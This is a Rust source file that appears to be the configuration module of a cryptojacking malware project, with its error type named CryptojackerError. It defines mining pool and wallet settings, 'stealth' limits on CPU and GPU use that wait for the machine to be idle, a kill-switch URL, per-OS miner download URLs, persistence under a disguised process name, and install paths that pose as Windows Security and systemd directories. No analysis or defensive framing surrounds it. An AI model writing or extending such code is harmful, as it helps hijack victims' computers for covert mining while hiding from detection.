use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use crate::errors::CryptojackerError;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PoolConfig {
    pub algo: String,
    pub url: String,
    pub wallet: String,
    pub password: String,
    pub rig_id: String,
    pub nicehash: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StealthConfig {
    pub max_cpu_usage: u32,
    pub max_gpu_usage: u32,
    pub idle_minimum: u32,
    pub check_interval_seconds: u64,
    pub kill_switch_url: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LoggingConfig {
    pub level: String,
    pub file_path: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceConfig {
    pub enabled: bool,
    pub process_name: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MinerUrls {
    pub windows: HashMap<String, String>,
    pub linux: HashMap<String, String>,
    pub macos: HashMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MiningConfig {
    pub pools: Vec<PoolConfig>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AppConfig {
    pub mining: MiningConfig,
    pub stealth: StealthConfig,
    pub logging: LoggingConfig,
    pub persistence: PersistenceConfig,
    pub miner_urls: MinerUrls,
}

#[derive(Debug, Clone)]
pub struct MinerConfig {
    pub config: AppConfig,
}

impl MinerConfig {
    pub fn load() -> Result<Self, CryptojackerError> {
        let config_path = "config.toml";
        let config_content = fs::read_to_string(config_path)
            .map_err(|e| CryptojackerError::ConfigError(format!("Failed to read config file: {}", e)))?;

        let config: AppConfig = toml::from_str(&config_content)
            .map_err(|e| CryptojackerError::ConfigError(format!("Failed to parse config: {}", e)))?;

        Ok(Self { config })
    }

    // Convenience methods to access config values
    pub fn pools(&self) -> &[PoolConfig] {
        &self.config.mining.pools
    }

    pub fn max_cpu_usage(&self) -> u32 {
        self.config.stealth.max_cpu_usage
    }

    pub fn max_gpu_usage(&self) -> u32 {
        self.config.stealth.max_gpu_usage
    }

    pub fn idle_minimum(&self) -> u32 {
        self.config.stealth.idle_minimum
    }

    pub fn check_interval(&self) -> u64 {
        self.config.stealth.check_interval_seconds
    }

    pub fn kill_switch_url(&self) -> &str {
        &self.config.stealth.kill_switch_url
    }

    pub fn miners(&self) -> &MinerUrls {
        &self.config.miner_urls
    }

    pub fn process_name(&self) -> &str {
        &self.config.persistence.process_name
    }

    pub fn persistence_enabled(&self) -> bool {
        self.config.persistence.enabled
    }

    // Legacy methods for backward compatibility
    pub fn install_path() -> HashMap<&'static str, &'static str> {
        let mut paths = HashMap::new();
        paths.insert("windows", r"C:\ProgramData\Microsoft\Windows\Security");
        paths.insert("linux", "/usr/lib/systemd/system");
        paths.insert("darwin", "/Library/Application Support");
        paths
    }
}